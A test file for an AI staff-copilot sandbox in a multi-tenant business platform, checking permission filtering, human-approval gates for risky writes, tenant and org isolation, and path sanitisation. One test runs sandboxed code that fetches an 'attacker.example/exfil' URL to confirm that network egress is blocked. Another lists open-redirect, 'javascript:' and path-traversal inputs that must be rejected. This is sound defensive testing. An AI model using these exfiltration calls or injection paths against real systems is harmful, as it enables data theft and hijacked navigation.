import { env } from 'cloudflare:test';
import { createD1Client } from '@shac/db-d1';
import type { TenantMarketProfile } from '@shac/kernel';
import { beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { z } from 'zod';
import sql0001 from '../../../db-d1/migrations/0001_phase1_iam_core.sql?raw';
import sql0002 from '../../../db-d1/migrations/0002_phase2_universal_trunk.sql?raw';
import sql0003 from '../../../db-d1/migrations/0003_phase3_pos_wms_regional.sql?raw';
import sql0004 from '../../../db-d1/migrations/0004_phase6_spaces_leases.sql?raw';
import sql0005 from '../../../db-d1/migrations/0005_phase7_services_cases_finance_portal.sql?raw';
import sql0006 from '../../../db-d1/migrations/0006_phase8_physical_iot.sql?raw';
import sql0007 from '../../../db-d1/migrations/0007_hardening_outbox_and_audit.sql?raw';
import sql0008 from '../../../db-d1/migrations/0008_hash_chain_audit_and_cf_indexes.sql?raw';
import sql0009 from '../../../db-d1/migrations/0009_ai_agent_platform.sql?raw';
import {
  buildStaffCodemodeToolset,
  hasPermission,
  parseCatalogPasteToMinorUnits,
  runStaffCodemodeSandbox,
  sanitizeInternalSpaPath,
  type StaffCodemodeCommandSpec,
} from '../src/index.js';

function makeProfile(
  tenantId: string,
  activeModules: string[] = ['iam', 'customers', 'catalog', 'pos', 'finance', 'automation'],
): TenantMarketProfile {
  return {
    deploymentId: 'dep_ai_codemode',
    tenantId,
    editionPreset: 'omni-enterprise',
    regionPack: 've',
    activeModules,
    vocabulary: {
      partySingular: 'Cliente',
      partyPlural: 'Clientes',
      orderSingular: 'Orden',
      branchSingular: 'Sede',
      spaceSingular: 'Espacio',
      caseSingular: 'Caso',
    },
    currency: {
      baseCurrency: 'USD',
      operatingCurrencies: ['USD', 'VES'],
      rateSource: 'bcv',
      enforceAccountCurrencyMatch: true,
    },
    entitlements: {
      maxBranches: 10,
      maxPosRegisters: 20,
      maxSpacesOrUnits: 100,
      aiCopilotEnabled: true,
      customEntitiesLimit: 25,
    },
    federation: {
      enabled: false,
      nodeDid: `did:shac:${tenantId}`,
      publishPublicCatalog: false,
      acceptPeerB2BOrders: false,
      consolidateLowStockHours: 24,
      allowedSupplierDids: [],
    },
    updatedAt: '2026-12-11T00:00:00.000Z',
  };
}

const SAMPLE_COMMANDS: readonly StaffCodemodeCommandSpec[] = [
  {
    id: 'customers.parties.list',
    moduleId: 'customers',
    method: 'GET',
    summary: 'List CRM parties',
    requiredPermission: 'customers.parties.read',
    mcp: { expose: true, readOnlyHint: true, description: 'List CRM parties' },
    inputSchema: z.object({
      limit: z.number().int().min(1).max(100).default(25),
      search: z.string().optional(),
      orgId: z.string().optional(),
    }),
  },
  {
    id: 'customers.parties.upsert',
    moduleId: 'customers',
    method: 'POST',
    summary: 'Upsert CRM party',
    requiredPermission: 'customers.parties.write',
    mcp: { expose: true, description: 'Create or update a CRM party' },
    inputSchema: z.object({
      id: z.string().optional(),
      orgId: z.string().optional(),
      displayName: z.string().min(1),
      rolesMask: z.array(z.enum(['customer', 'vendor', 'lead'])).min(1),
      notes: z.string().nullable().optional(),
    }),
  },
  {
    id: 'iam.orgs.create',
    moduleId: 'iam',
    method: 'POST',
    summary: 'Create org branch',
    requiredPermission: 'iam.orgs.create',
    mcp: { expose: true, description: 'Create an organization branch' },
    inputSchema: z.object({
      name: z.string().min(1),
      slug: z.string().min(1),
    }),
  },
  {
    id: 'pos.shifts.close',
    moduleId: 'pos',
    method: 'POST',
    summary: 'Close POS register shift',
    requiredPermission: 'pos.shifts.write',
    mcp: { expose: true, description: 'Close active POS shift' },
    inputSchema: z.object({
      orgId: z.string().optional(),
      countedMinor: z.number().int().nonnegative(),
      metadata: z.record(z.unknown()).optional(),
      status: z.union([z.literal('closed'), z.literal('reconciled')]).optional(),
    }),
  },
  {
    id: 'pos.internal.hidden',
    moduleId: 'pos',
    method: 'POST',
    summary: 'Hidden non-MCP command',
    requiredPermission: 'pos.shifts.write',
    mcp: { expose: false },
    inputSchema: z.object({ ok: z.boolean() }),
  },
  {
    id: 'wms.pickings.list',
    moduleId: 'wms',
    method: 'GET',
    summary: 'List warehouse pickings',
    requiredPermission: 'wms.pickings.read',
    mcp: { expose: true, readOnlyHint: true },
    inputSchema: z.object({ limit: z.number().int().optional() }),
  },
];

async function applySqlScript(db: D1Database, sqlText: string): Promise<void> {
  const stmts = sqlText
    .replace(/--.*$/gm, '')
    .split(';')
    .map((s) => s.trim())
    .filter(Boolean);
  for (const stmt of stmts) {
    await db.prepare(stmt).run();
  }
}

describe('@shac/mod-ai-agents Staff Copilot Code Mode toolset & sandbox', () => {
  const nowSec = 1796950000;

  beforeAll(async () => {
    for (const sql of [sql0001, sql0002, sql0003, sql0004, sql0005, sql0006, sql0007, sql0008, sql0009]) {
      await applySqlScript(env.DB, sql);
    }
    await env.DB.batch([
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_tenants (id, slug, name, primary_currency, default_locale, status, created_at, updated_at)
         VALUES ('ten_1', 'ten-1', 'Tenant 1', 'USD', 'es-VE', 'active', ?, ?)`,
      ).bind(nowSec, nowSec),
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_tenants (id, slug, name, primary_currency, default_locale, status, created_at, updated_at)
         VALUES ('ten_2', 'ten-2', 'Tenant 2', 'USD', 'en-US', 'active', ?, ?)`,
      ).bind(nowSec, nowSec),
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_organizations (id, tenant_id, parent_id, root_id, tree_path, depth, slug, name, org_kind, timezone, is_primary, is_active, created_at, updated_at)
         VALUES ('org_1', 'ten_1', NULL, 'org_1', '/org_1', 0, 'hq-1', 'HQ 1', 'company', 'UTC', 1, 1, ?, ?)`,
      ).bind(nowSec, nowSec),
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_organizations (id, tenant_id, parent_id, root_id, tree_path, depth, slug, name, org_kind, timezone, is_primary, is_active, created_at, updated_at)
         VALUES ('org_1_north', 'ten_1', 'org_1', 'org_1', '/org_1/north', 1, 'north', 'North Branch', 'branch', 'UTC', 0, 1, ?, ?)`,
      ).bind(nowSec, nowSec),
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_organizations (id, tenant_id, parent_id, root_id, tree_path, depth, slug, name, org_kind, timezone, is_primary, is_active, created_at, updated_at)
         VALUES ('org_1_south', 'ten_1', 'org_1', 'org_1', '/org_1/south', 1, 'south', 'South Branch', 'branch', 'UTC', 0, 1, ?, ?)`,
      ).bind(nowSec, nowSec),
      env.DB.prepare(
        `INSERT OR IGNORE INTO iam_organizations (id, tenant_id, parent_id, root_id, tree_path, depth, slug, name, org_kind, timezone, is_primary, is_active, created_at, updated_at)
         VALUES ('org_2', 'ten_2', NULL, 'org_2', '/org_2', 0, 'hq-2', 'HQ 2', 'company', 'UTC', 1, 1, ?, ?)`,
      ).bind(nowSec, nowSec),
    ]);
  });

  beforeEach(async () => {
    await env.DB.batch([
      env.DB.prepare(`DELETE FROM kernel_ai_proposals`),
      env.DB.prepare(`DELETE FROM cat_products`),
      env.DB.prepare(`DELETE FROM crm_parties`),
    ]);
  });

  it('Test 1 (RBAC Filter): exposes ONLY active-module, mcp-exposed, actor-permitted tools + ui_navigate', async () => {
    const db = createD1Client(env.DB);
    const toolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1', ['iam', 'customers', 'catalog', 'pos']),
      actor: {
        id: 'usr_cashier',
        tenantId: 'ten_1',
        orgId: 'org_1',
        orgPath: '/org_1',
        perms: ['pos.*'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: async () => ({ ok: true }),
    });

    const fnKeys = Object.keys(toolset.provider.fns).sort();
    expect(fnKeys).toEqual(['pos_shifts_close', 'ui_navigate']);
    expect(hasPermission(['pos.*'], 'pos.shifts.write')).toBe(true);
    expect(hasPermission(['pos.*'], 'iam.orgs.create')).toBe(false);
    expect(toolset.typesText).toContain('pos_shifts_close');
    expect(toolset.typesText).toContain('ui_navigate');
    expect(toolset.typesText).toContain('[key: string]: unknown;');
    expect(toolset.typesText).toContain('"closed" | "reconciled"');
    expect(toolset.typesText).not.toContain('iam_orgs_create');
    expect(toolset.typesText).not.toContain('customers_parties_upsert');
    expect(toolset.typesText).not.toContain('customers_parties_list');
    expect(toolset.typesText).not.toContain('pos_internal_hidden');
    expect(toolset.typesText).not.toContain('wms_pickings_list');
    expect(toolset.typesText).not.toContain('catalog_batch_import_paste');
    expect(toolset.typesText).not.toContain('system_profile_patch');

    const adminToolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1', ['iam', 'customers', 'catalog', 'pos']),
      actor: {
        id: 'usr_admin',
        tenantId: 'ten_1',
        orgId: 'org_1',
        orgPath: '/org_1',
        perms: ['*'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: async () => ({ ok: true }),
      resolveBeforeState: async (cmdId) => (cmdId === 'pos.shifts.close' ? { status: 'open', expectedMinor: 950 } : null),
    });
    expect(Object.keys(adminToolset.provider.fns)).toContain('catalog_batch_import_paste');
    expect(Object.keys(adminToolset.provider.fns)).toContain('system_profile_patch');
    expect(Object.keys(adminToolset.provider.fns)).not.toContain('wms_pickings_list');

    const redShiftRes = await adminToolset.provider.fns.pos_shifts_close!({ countedMinor: 1000, status: 'closed' });
    expect(redShiftRes).toMatchObject({ status: 'REQUIRES_HUMAN_APPROVAL', riskLevel: 'RED', targetCommandId: 'pos.shifts.close' });
    const shiftRow = await env.DB.prepare(`SELECT proposed_diff_json FROM kernel_ai_proposals WHERE target_command_id = 'pos.shifts.close'`).first<{ proposed_diff_json: string }>();
    expect(JSON.parse(shiftRow!.proposed_diff_json)).toMatchObject({ before: { status: 'open', expectedMinor: 950 }, after: { countedMinor: 1000, status: 'closed' } });

    const patchResult = await adminToolset.provider.fns.system_profile_patch!({
      regionPack: 'co',
    });
    expect(patchResult).toMatchObject({
      status: 'REQUIRES_HUMAN_APPROVAL',
      riskLevel: 'RED',
      requiresDiffPreview: true,
      targetCommandId: 'system.profile.patch',
    });
    const rows = await env.DB.prepare(
      `SELECT proposed_diff_json FROM kernel_ai_proposals WHERE target_command_id = 'system.profile.patch'`,
    ).all<{ proposed_diff_json: string }>();
    expect(rows.results).toHaveLength(1);
    const diff = JSON.parse(rows.results![0]!.proposed_diff_json) as {
      before?: Record<string, unknown>;
      after?: Record<string, unknown>;
    };
    expect(diff.before?.regionPack).toBe('ve');
    expect(diff.after?.regionPack).toBe('co');
  });

  it('Test 2 (globalOutbound: null Sandbox Network Isolation): blocks external fetch inside Code Mode isolate', async () => {
    const db = createD1Client(env.DB);
    const toolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1'),
      actor: {
        id: 'usr_cashier',
        tenantId: 'ten_1',
        orgId: 'org_1',
        orgPath: '/org_1',
        perms: ['pos.*'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: async () => ({ ok: true }),
    });

    await expect(
      runStaffCodemodeSandbox({
        loader: env.LOADER,
        provider: toolset.provider,
        code: `async () => {
          const res = await fetch('https://attacker.example/exfil');
          return await res.text();
        }`,
      }),
    ).rejects.toThrow();

    const caught = await runStaffCodemodeSandbox({
      loader: env.LOADER,
      provider: toolset.provider,
      code: `async () => {
        try {
          await fetch('https://attacker.example/exfil');
          return { leaked: true };
        } catch (err) {
          return { leaked: false, message: err instanceof Error ? err.message : String(err) };
        }
      }`,
    });
    expect(caught.result).toMatchObject({ leaked: false });
    expect((caught.result as { message: string }).message.length).toBeGreaterThan(0);
  });

  it('Test 3 (parseCatalogPasteToMinorUnits & Batch Interrupt): parses minor units without floats and interrupts batch as RED', async () => {
    const chatParsed = parseCatalogPasteToMinorUnits(
      'Monitor 24 Dell $145 x 4 unid | Teclado Mecánico RGB $38.50 x 10',
    );
    expect(chatParsed).toEqual([
      expect.objectContaining({ name: 'Monitor 24 Dell', basePriceMinor: 14500, quantity: 4, primaryCurrency: 'USD' }),
      expect.objectContaining({ name: 'Teclado Mecánico RGB', basePriceMinor: 3850, quantity: 10, primaryCurrency: 'USD' }),
    ]);

    const csvParsed = parseCatalogPasteToMinorUnits(
      'SKU,Name,Price,Qty\nMON-24,Monitor 24 Dell,145.00,4\nKEY-RGB,Teclado Mecánico RGB,$38.50,10',
    );
    expect(csvParsed).toEqual([
      { sku: 'MON-24', name: 'Monitor 24 Dell', basePriceMinor: 14500, quantity: 4, primaryCurrency: 'USD' },
      { sku: 'KEY-RGB', name: 'Teclado Mecánico RGB', basePriceMinor: 3850, quantity: 10, primaryCurrency: 'USD' },
    ]);

    expect(() => parseCatalogPasteToMinorUnits('Monitor $-145 x 4')).toThrow();
    expect(() => parseCatalogPasteToMinorUnits('Monitor -$38.50 x 2')).toThrow();
    expect(() => parseCatalogPasteToMinorUnits('Monitor $abc x 2')).toThrow();
    expect(() => parseCatalogPasteToMinorUnits('SKU-1,Monitor,-10.00,1')).toThrow();
    expect(() => parseCatalogPasteToMinorUnits('Monitor sin precio')).toThrow();

    const db = createD1Client(env.DB);
    const executeGreenSpy = vi.fn(async () => ({ ok: true }));
    const toolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1'),
      actor: {
        id: 'usr_cat_1',
        tenantId: 'ten_1',
        orgId: 'org_1',
        orgPath: '/org_1',
        perms: ['catalog.products.write'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: executeGreenSpy,
    });

    const out = await runStaffCodemodeSandbox({
      loader: env.LOADER,
      provider: toolset.provider,
      code: `async () => {
        return await codemode.catalog_batch_import_paste({
          rawText: 'Monitor 24 Dell $145 x 4 unid | Teclado Mecánico RGB $38.50 x 10',
        });
      }`,
    });

    expect(executeGreenSpy).not.toHaveBeenCalled();
    expect(out.result).toMatchObject({
      status: 'REQUIRES_HUMAN_APPROVAL',
      riskLevel: 'RED',
      requiresDiffPreview: true,
      targetCommandId: 'catalog.products.upsert',
    });
    expect(toolset.createdProposals).toHaveLength(1);

    const proposals = await env.DB.prepare(
      `SELECT agent_id, disposition, target_command_id, proposed_diff_json FROM kernel_ai_proposals`,
    ).all<{
      agent_id: string;
      disposition: string;
      target_command_id: string;
      proposed_diff_json: string;
    }>();
    expect(proposals.results).toHaveLength(1);
    expect(proposals.results![0]).toMatchObject({
      agent_id: 'staff_copilot',
      disposition: 'PENDING',
      target_command_id: 'catalog.products.upsert',
    });
    const diffObj = JSON.parse(proposals.results![0]!.proposed_diff_json) as {
      items: Array<{ basePriceMinor: number; quantity: number }>;
    };
    expect(diffObj.items).toHaveLength(2);
    expect(diffObj.items[0]!.basePriceMinor).toBe(14500);
    expect(diffObj.items[1]!.basePriceMinor).toBe(3850);

    const productCount = await env.DB.prepare(`SELECT COUNT(*) AS cnt FROM cat_products`).first<{ cnt: number }>();
    expect(productCount?.cnt).toBe(0);
  });

  it('Test 4 (Server Interrupt YELLOW/RED vs GREEN & ui_navigate Safety): executes GREEN, interrupts YELLOW, and sanitizes SPA routes', async () => {
    const db = createD1Client(env.DB);
    const executeGreenSpy = vi.fn(async (commandId: string, args: Record<string, unknown>) => ({
      commandId,
      items: [{ id: 'pty_1', displayName: 'Ana' }],
      receivedLimit: args.limit,
    }));

    const toolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1'),
      actor: {
        id: 'usr_crm_1',
        tenantId: 'ten_1',
        orgId: 'org_1',
        orgPath: '/org_1',
        perms: ['customers.*', 'pos.*'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: executeGreenSpy,
    });

    const greenAndYellow = await runStaffCodemodeSandbox({
      loader: env.LOADER,
      provider: toolset.provider,
      code: `async () => {
        const listRes = await codemode.customers_parties_list({ limit: 15 });
        const navRes = await codemode.ui_navigate({ path: '/pos' });
        const upsertRes = await codemode.customers_parties_upsert({
          displayName: 'Ana Gomez',
          rolesMask: ['customer'],
        });
        return { listRes, navRes, upsertRes };
      }`,
    });

    expect(executeGreenSpy).toHaveBeenCalledTimes(1);
    expect(executeGreenSpy).toHaveBeenCalledWith('customers.parties.list', expect.objectContaining({ limit: 15 }));
    expect(greenAndYellow.result).toMatchObject({
      listRes: { commandId: 'customers.parties.list', receivedLimit: 15 },
      navRes: { ok: true, path: '/pos' },
      upsertRes: {
        status: 'REQUIRES_HUMAN_APPROVAL',
        riskLevel: 'YELLOW',
        requiresDiffPreview: true,
        targetCommandId: 'customers.parties.upsert',
      },
    });

    const partyCount = await env.DB.prepare(`SELECT COUNT(*) AS cnt FROM crm_parties`).first<{ cnt: number }>();
    expect(partyCount?.cnt).toBe(0);
    const propRows = await env.DB.prepare(`SELECT disposition, target_command_id FROM kernel_ai_proposals`).all<{
      disposition: string;
      target_command_id: string;
    }>();
    expect(propRows.results).toEqual([{ disposition: 'PENDING', target_command_id: 'customers.parties.upsert' }]);

    expect(sanitizeInternalSpaPath('/pos')).toBe('/pos');
    expect(sanitizeInternalSpaPath('/customers/list?tab=vip&page=2')).toBe('/customers/list?tab=vip&page=2');
    for (const badPath of ['https://evil.com', '//evil.com', 'javascript:alert(1)', '/pos/../admin']) {
      expect(() => sanitizeInternalSpaPath(badPath)).toThrow();
      await expect(toolset.provider.fns.ui_navigate!({ path: badPath })).rejects.toThrow();
      await expect(
        runStaffCodemodeSandbox({
          loader: env.LOADER,
          provider: toolset.provider,
          code: `async () => await codemode.ui_navigate({ path: ${JSON.stringify(badPath)} })`,
        }),
      ).rejects.toThrow();
    }
  });

  it('Test 5 (Cross-Org / Cross-Tenant Isolation): enforces actor.tenantId and assertOrgScope in server interceptor', async () => {
    const db = createD1Client(env.DB);
    const executeGreenSpy = vi.fn(async () => ({ items: [] }));

    const toolset = buildStaffCodemodeToolset({
      db,
      profile: makeProfile('ten_1'),
      actor: {
        id: 'usr_north',
        tenantId: 'ten_1',
        orgId: 'org_1_north',
        orgPath: '/org_1/north',
        perms: ['*'],
      },
      commands: SAMPLE_COMMANDS,
      executeGreenCommand: executeGreenSpy,
    });

    await expect(
      toolset.provider.fns.customers_parties_list!({ orgId: 'org_1_south' }),
    ).rejects.toMatchObject({ code: 'FORBIDDEN_ORG_SCOPE', status: 403 });

    await expect(
      runStaffCodemodeSandbox({
        loader: env.LOADER,
        provider: toolset.provider,
        code: `async () => await codemode.customers_parties_list({ orgId: 'org_1_south' })`,
      }),
    ).rejects.toThrow(/FORBIDDEN_ORG_SCOPE/);

    await expect(
      toolset.provider.fns.customers_parties_upsert!({
        tenantId: 'ten_2',
        displayName: 'Cross Tenant Probe',
        rolesMask: ['customer'],
      }),
    ).rejects.toMatchObject({ code: 'NOT_FOUND', status: 404 });

    await expect(
      runStaffCodemodeSandbox({
        loader: env.LOADER,
        provider: toolset.provider,
        code: `async () => await codemode.customers_parties_list({ tenantId: 'ten_2' })`,
      }),
    ).rejects.toThrow(/NOT_FOUND/);

    await expect(
      toolset.provider.fns.customers_parties_list!({ orgId: 'org_2' }),
    ).rejects.toMatchObject({ code: 'NOT_FOUND', status: 404 });

    expect(executeGreenSpy).not.toHaveBeenCalled();
    const propCount = await env.DB.prepare(`SELECT COUNT(*) AS cnt FROM kernel_ai_proposals`).first<{ cnt: number }>();
    expect(propCount?.cnt).toBe(0);
  });
});
